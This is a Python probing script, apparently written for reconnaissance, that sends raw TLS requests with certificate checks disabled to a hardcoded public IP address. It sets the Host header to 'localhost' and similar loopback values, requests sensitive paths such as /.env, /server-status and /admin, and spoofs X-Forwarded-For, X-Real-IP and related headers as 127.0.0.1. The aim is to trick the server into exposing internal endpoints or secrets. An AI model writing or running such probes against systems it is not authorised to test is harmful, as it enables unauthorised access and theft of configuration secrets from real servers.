import socket, ssl, time

IP = '52.48.213.89'
RX = 'xexec-redirects.production.core.rg-cdn.net'

def req(ip, host, path='/', method='GET', t=6.0, mx=2000, hdrs=None):
    t0 = time.time()
    try:
        s = socket.create_connection((ip, 443), timeout=t); s.settimeout(t)
        cs = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cs.check_hostname = False; cs.verify_mode = ssl.CERT_NONE
        s = cs.wrap_socket(s, server_hostname=host)
        hs = 'Host: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n' % host
        if hdrs: hs += hdrs
        s.sendall(('%s %s HTTP/1.1\r\n%sConnection: close\r\n\r\n' % (method, path, hs)).encode())
        d = b''
        while len(d) < mx:
            try: x = s.recv(4096)
            except Exception: break
            if not x: break
            d += x
        s.close()
        head, _, body = d.partition(b'\r\n\r\n')
        lines = head.decode('latin1', 'replace').split('\r\n')
        st = (lines[0] if lines else 'EMPTY')
        h = {}
        for l in lines[1:]:
            if ':' in l:
                k, v = l.split(':', 1); h[k.strip().lower()] = v.strip()
        return st, h, body, time.time() - t0
    except Exception as e:
        return 'ERR %s' % type(e).__name__, {}, b'', time.time() - t0

print('== HOST localhost (paths)')
for p in ['/', '/nginx_status', '/status', '/healthz', '/metrics', '/server-status', '/redirect', '/config',
          '/.env', '/api', '/debug', '/admin', '/favicon.ico']:
    st, h, body, dt = req(IP, 'localhost', p)
    print('L', p, '=>', st[:26], 'len=%d' % len(body), 'loc=' + h.get('location', '')[:50], body[:60].decode('utf8', 'replace').replace('\n', ' '))

print('== HOST localhost spoof XFF')
for hd in ['X-Forwarded-For: 127.0.0.1\r\n', 'X-Real-IP: 127.0.0.1\r\n', 'X-Forwarded-For: 127.0.0.1, 52.48.250.174\r\n',
           'Forwarded: for=127.0.0.1\r\nX-Forwarded-For: 127.0.0.1\r\n', 'X-Originating-IP: 127.0.0.1\r\n']:
    st, h, body, dt = req(IP, 'localhost', '/', hdrs=hd)
    print('LF', hd.replace('\r\n', ';')[:48], '=>', st[:26], 'len=%d' % len(body), body[:60].decode('utf8', 'replace').replace('\n', ' '))
for hh in ['127.0.0.1', '0.0.0.0', 'localhost:443', 'localhost.', '[::1]', 'xexec-redirects']:
    st, h, body, dt = req(IP, hh, '/')
    print('LH', hh, '=>', st[:26], 'len=%d' % len(body), 'loc=' + h.get('location', '')[:60])

print('DONE-A')
